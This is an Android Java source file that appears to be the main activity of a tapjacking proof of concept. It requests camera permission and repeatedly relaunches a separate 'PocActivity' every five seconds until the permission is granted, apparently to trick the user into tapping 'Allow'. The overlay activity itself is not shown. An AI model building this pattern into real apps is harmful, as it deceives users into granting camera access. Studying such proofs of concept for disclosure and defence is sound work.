package com.poc.abortpiptapjack;

import android.Manifest;
import android.app.Activity;
import android.app.ActivityOptions;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.view.View;

import androidx.annotation.Nullable;

public class MainActivity extends Activity {

    public static boolean NEED_STOP = false;

    public void runPoc() {
        new Thread(()->{
            requestPermissions(new String[]{Manifest.permission.CAMERA},1);
            while (!NEED_STOP) {
                startActivity(new Intent(MainActivity.this, PocActivity.class));
                try {
                    Thread.sleep(5000);
                } catch (InterruptedException e) {
                    throw new RuntimeException(e);
                }
            }
        }).start();

        new Thread(()->{
            while (true) {
                if (getPackageManager().checkPermission(Manifest.permission.CAMERA,getPackageName())
                        == PackageManager.PERMISSION_GRANTED) {
                    System.out.println("Check need stop...");
                    NEED_STOP = true;
                    break;
                }
            }
        }).start();
    }

    @Override
    protected void onCreate(@Nullable Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.main);
        findViewById(R.id.button).setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                NEED_STOP = false;
                runPoc();
            }
        });
    }
}
